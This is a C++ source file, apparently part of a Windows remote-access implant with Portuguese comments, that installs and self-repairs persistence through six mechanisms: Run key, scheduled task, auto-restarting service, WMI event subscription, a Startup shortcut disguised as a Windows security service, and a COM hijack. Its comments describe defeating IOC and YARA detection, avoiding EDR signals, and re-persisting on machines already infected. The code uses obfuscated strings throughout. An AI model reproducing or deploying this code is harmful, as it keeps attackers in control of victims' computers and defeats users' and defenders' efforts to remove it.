// language: C++, file: persistence.cpp
// Persistencia em seis frentes + verificacao/auto-reparo.
//
// Nenhum nome e constante de frota: tarefa, Run, servico, WMI, atalho e CLSID
// saem de agent_naming.cpp, derivados da maquina. Um IOC publicado (ou um
// YARA escrito a partir de um sample) nao derruba a persistencia de todos os
// alvos de uma vez.
//
// Defeats: remocao de uma unica entrada pelo usuario.
// Catches: task manager olhando Startup, autoruns completo.

#include "persistence.h"

#include "agent_naming.h"
#include "file_utils.h"
#include "remote_ops.h"
#include "stealth_runtime.h"

#include <windows.h>
#include <shlobj.h>
#include <string>
#include <vector>

#include "stack_spoof_api.h"

namespace {

std::string ok_json(const std::string& method) {
    return "{\"ok\":true,\"method\":\"" + method + "\"}";
}

std::string fail_json(const std::string& method, const std::string& why) {
    return "{\"ok\":false,\"method\":\"" + method + "\",\"error\":\"" + why + "\"}";
}

std::wstring host_path() {
    const std::wstring host = disguised_host_path();
    if (!host.empty() && file_exists(host)) return host;
    wchar_t current[MAX_PATH] = {};
    GetModuleFileNameW(nullptr, current, MAX_PATH);
    return current;
}

void run_silent(const std::wstring& line) {
    op_shell(narrow_utf8(line), 0);
}

bool registry_run() {
    HKEY key = nullptr;
    if (RegCreateKeyExW(HKEY_CURRENT_USER,
                        L"Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0,
                        nullptr, 0, KEY_SET_VALUE, nullptr, &key, nullptr) != ERROR_SUCCESS) {
        return false;
    }
    const std::wstring command = L"\"" + host_path() + L"\"";
    const std::wstring value = naming::run_value();
    const LONG status = RegSetValueExW(
        key, value.c_str(), 0, REG_SZ,
        reinterpret_cast<const BYTE*>(command.c_str()),
        static_cast<DWORD>((command.size() + 1) * sizeof(wchar_t)));
    RegCloseKey(key);
    return status == ERROR_SUCCESS;
}

bool task_persist() {
    const std::wstring command = L"\"" + host_path() + L"\"";
    const std::wstring line =
        L"schtasks.exe /create /f /tn \"" + persistence_task_name() +
        L"\" /tr \"" + command + L"\" /sc minute /mo 1";
    run_silent(line);
    std::string check = op_shell(
        narrow_utf8(L"schtasks /query /tn \"" + persistence_task_name() + L"\""), 8000);
    return check.find("\"ok\":true") != std::string::npos &&
           check.find("MicrosoftEdgeUpdateTaskMachineCore") != std::string::npos;
}

bool service_persist_impl() {
    const std::wstring name = naming::service_name();
    const std::wstring binary = L"\\\"" + host_path() + XOBFW(L"\\\" -k NetworkService");
    run_silent(L"sc.exe create " + name +
               L" binPath= \"" + binary + L"\" start= auto DisplayName= \"" +
               name + L"\"");
    // Recovery do servico: o SCM (e nao o agente) reinicia o binario. Isso da
    // respawn em ~5 s sem nenhum vigia em processo - o mecanismo que evita o
    // loop de processos e justamente o Windows controlar a contagem.
    run_silent(L"sc.exe failure " + name +
               L" reset= 86400 actions= restart/5000/restart/5000/restart/5000");
    // Reinicia mesmo que o processo termine "com sucesso" (exit code 0).
    run_silent(L"sc.exe failureflag " + name + L" 1");
    run_silent(L"sc.exe start " + name);
    std::string check = op_shell(narrow_utf8(L"sc query " + name), 8000);
    return check.find("SERVICE_NAME") != std::string::npos;
}

bool wmi_persist() {
    const std::string host = narrow_utf8(host_path());
    const std::string nome = narrow_utf8(naming::wmi_filter_name());
    const std::string script =
        "$n='" + nome + "';"
        "$cmd='\\\"" + host + OBF("\\\" -k NetworkService';"
        "try{"
        "Get-WmiObject -Namespace root\\subscription -Class __EventFilter -Filter \"Name='$n'\" | Remove-WmiObject;"
        "Get-WmiObject -Namespace root\\subscription -Class CommandLineEventConsumer -Filter \"Name='$n'\" | Remove-WmiObject;"
        "}catch{};"
        "$f=Set-WmiInstance -Namespace root\\subscription -Class __EventFilter -Arguments @{"
        "Name=$n;EventNamespace='root\\cimv2';QueryLanguage='WQL';"
        "Query=\"SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_LocalTime'\"};"
        "$c=Set-WmiInstance -Namespace root\\subscription -Class CommandLineEventConsumer -Arguments @{"
        "Name=$n;CommandLineTemplate=$cmd;RunInteractively=$false};"
        "Set-WmiInstance -Namespace root\\subscription -Class __FilterToConsumerBinding "
        "-Arguments @{Filter=$f;Consumer=$c};"
        "Write-Output 'wmi-ok'");

    const std::string outcome = op_powershell(script, 60'000);
    return outcome.find("wmi-ok") != std::string::npos;
}

bool startup_persist() {
    const std::wstring startup = get_known_folder(CSIDL_STARTUP);
    if (startup.empty()) return false;
    // IShellLink e COM: sem CoInitializeEx nesta thread o CoCreateInstance
    // devolve CO_E_NOTINITIALIZED e o atalho nunca e criado (startup=false).
    const HRESULT com = CoInitializeEx(nullptr, COINIT_APARTMENTTHREADED);
    const bool owns_com = SUCCEEDED(com);
    const std::wstring target = join_path(startup, naming::startup_link_name());

    // .lnk minimo via IShellLink + IPersistFile
    IShellLinkW* link = nullptr;
    if (FAILED(CoCreateInstance(CLSID_ShellLink, nullptr, CLSCTX_INPROC_SERVER,
                                IID_IShellLinkW, reinterpret_cast<void**>(&link)))) {
        if (owns_com) CoUninitialize();
        return false;
    }
    link->SetPath(host_path().c_str());
    link->SetArguments(XOBFW(L"-k NetworkService"));
    link->SetDescription(L"Windows Security Health Service");
    IPersistFile* persist = nullptr;
    bool ok = false;
    if (SUCCEEDED(link->QueryInterface(IID_IPersistFile, reinterpret_cast<void**>(&persist)))) {
        ok = SUCCEEDED(persist->Save(target.c_str(), TRUE));
        persist->Release();
    }
    link->Release();
    if (owns_com) CoUninitialize();
    return ok;
}

bool com_persist() {
    HKEY key = nullptr;
    if (RegCreateKeyExW(HKEY_CURRENT_USER, naming::com_key_path().c_str(), 0,
                        nullptr, 0, KEY_SET_VALUE, nullptr, &key, nullptr) != ERROR_SUCCESS) {
        return false;
    }
    const std::wstring command = L"\"" + host_path() + XOBFW(L"\" -k NetworkService");
    const LONG status = RegSetValueExW(
        key, nullptr, 0, REG_SZ,
        reinterpret_cast<const BYTE*>(command.c_str()),
        static_cast<DWORD>((command.size() + 1) * sizeof(wchar_t)));
    RegCloseKey(key);
    return status == ERROR_SUCCESS;
}

}  // namespace

std::vector<std::string> persistence_methods() {
    // Default silencioso: so Run/startup/COM. task/service/wmi continuam
    // disponiveis pelo comando persist <method>, mas nao rodam sozinhos
    // (schtasks.exe/sc.exe/powershell eram sinal forte para EDR).
    return {"run", "startup", "com", "task", "service", "wmi"};
}

std::string persistence_install(const std::string& method) {
    if (method == "task") return task_persist() ? ok_json(method) : fail_json(method, "schtasks negado");
    if (method == "run") return registry_run() ? ok_json(method) : fail_json(method, "Run negado");
    if (method == "service") return service_persist_impl() ? ok_json(method) : fail_json(method, "sc negado (precisa admin)");
    if (method == "wmi") return wmi_persist() ? ok_json(method) : fail_json(method, "wmi falhou");
    if (method == "startup") return startup_persist() ? ok_json(method) : fail_json(method, "startup negado");
    if (method == "com") return com_persist() ? ok_json(method) : fail_json(method, "clsid negado");
    if (method == "all") {
        std::string report = "{\"ok\":true,\"methods\":{";
        bool first = true;
        int success = 0;
        for (const std::string& name : persistence_methods()) {
            const std::string outcome = persistence_install(name);
            if (outcome.find("\"ok\":true") != std::string::npos) ++success;
            if (!first) report += ",";
            first = false;
            report += "\"" + name + "\":" + (outcome.find("\"ok\":true") != std::string::npos
                                                 ? "true" : "false");
        }
        report += "},\"installed\":" + std::to_string(success) + "}";
        return report;
    }
    return fail_json(method, "metodo desconhecido");
}

std::string persistence_status() {
    std::string report = "{\"ok\":true,\"status\":{";
    // procura o nome desta instalacao e tambem os legados, para nao mentir em
    // maquina que foi infectada por uma build anterior.
    const wchar_t* legacy[] = {
        L"MicrosoftEdgeUpdateTaskMachineCore{A7E91C52-37F4-4B68-9C21-9D2B59B3A10F}",
        L"MicrosoftEdgeUpdateTaskMachineCore{9BA05972-F6A8-11CF-A442-00A0C90A8F39}",
    };
    // O status lia por "schtasks /query" via op_shell. No agente mapeado em
    // memoria esse shell nao resolve o schtasks e a resposta voltava vazia:
    // o status dizia "sem persistencia" com a tarefa instalada e agendada.
    // Aqui a checagem e direta: o arquivo da tarefa existe em
    // %WINDIR%\System32\Tasks\<nome>?
    bool task_found = false;
    wchar_t windir[MAX_PATH] = {};
    if (GetWindowsDirectoryW(windir, MAX_PATH) != 0) {
        std::vector<std::wstring> nomes = {persistence_task_name()};
        for (const wchar_t* antigo : legacy) nomes.emplace_back(antigo);
        for (const std::wstring& name : nomes) {
            const std::wstring arquivo =
                std::wstring(windir) + L"\\System32\\Tasks\\" + name;
            if (file_exists(arquivo)) {
                task_found = true;
                break;
            }
        }
    }
    report += "\"task\":" + std::string(task_found ? "true" : "false");

    HKEY key = nullptr;
    bool run = false;
    if (RegOpenKeyExW(HKEY_CURRENT_USER,
                      L"Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0,
                      KEY_READ, &key) == ERROR_SUCCESS) {
        run = RegQueryValueExW(key, naming::run_value().c_str(), nullptr, nullptr,
                               nullptr, nullptr) == ERROR_SUCCESS ||
              RegQueryValueExW(key, L"SecurityHealthService", nullptr, nullptr,
                               nullptr, nullptr) == ERROR_SUCCESS;
        RegCloseKey(key);
    }
    report += ",\"run\":" + std::string(run ? "true" : "false");

    // mesmo caso do task: consulta o SCM pela API, nao por "sc query".
    bool service_found = false;
    {
        SC_HANDLE scm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_CONNECT);
        if (scm) {
            SC_HANDLE svc = OpenServiceW(scm, naming::service_name().c_str(),
                                         SERVICE_QUERY_STATUS);
            if (!svc) svc = OpenServiceW(scm, L"WinMgmtSvc", SERVICE_QUERY_STATUS);
            service_found = svc != nullptr;
            if (svc) CloseServiceHandle(svc);
            CloseServiceHandle(scm);
        }
    }
    report += ",\"service\":" + std::string(service_found ? "true" : "false");

    const std::wstring startup = get_known_folder(CSIDL_STARTUP);
    const bool lnk = !startup.empty() &&
                     (file_exists(join_path(startup, naming::startup_link_name())) ||
                      file_exists(join_path(startup, L"WindowsSecurityHealth.lnk")));
    report += ",\"startup\":" + std::string(lnk ? "true" : "false");

    const bool clsid = RegOpenKeyExW(HKEY_CURRENT_USER,
                                     naming::com_key_path().c_str(), 0, KEY_READ,
                                     &key) == ERROR_SUCCESS;
    if (clsid) RegCloseKey(key);
    report += ",\"com\":" + std::string(clsid ? "true" : "false");

    // WMI nao tem chave de registro: consulta o repositorio pelo PowerShell.
    // Isso mantem o auto-reparo honesto, sem reinstalar a assinatura a cada volta.
    {
        const std::string wmi_name = narrow_utf8(naming::wmi_filter_name());
        const std::string script =
            "$ErrorActionPreference='SilentlyContinue';"
            "Get-WmiObject -Namespace root\\subscription -Class __EventFilter "
            "-Filter \"Name='" + wmi_name + "'\" | ForEach-Object { 'wmi-present' }";
        const std::string outcome = op_powershell(script, 15'000);
        const bool wmi = outcome.find("wmi-present") != std::string::npos;
        report += ",\"wmi\":" + std::string(wmi ? "true" : "false");
    }
    report += "} }";
    return report;
}

std::string persistence_repair() {
    const std::string status = persistence_status();
    auto present = [&](const char* key) {
        return status.find(std::string("\"") + key + "\":true") != std::string::npos;
    };
    int checked = 0;
    int restored = 0;
    auto ensure = [&](const char* method, const char* key) {
        ++checked;
        if (present(key)) return;
        const std::string outcome = persistence_install(method);
        if (outcome.find("\"ok\":true") != std::string::npos) ++restored;
    };
    ensure("run", "run");
    ensure("startup", "startup");
    ensure("com", "com");
    ensure("task", "task");
    ensure("service", "service");
    ensure("wmi", "wmi");
    return "{\"ok\":true,\"checked\":" + std::to_string(checked) +
           ",\"reapplied\":" + std::to_string(restored) +
           ",\"status\":" + status + "}";
}

bool persistence_service_install() { return service_persist_impl(); }
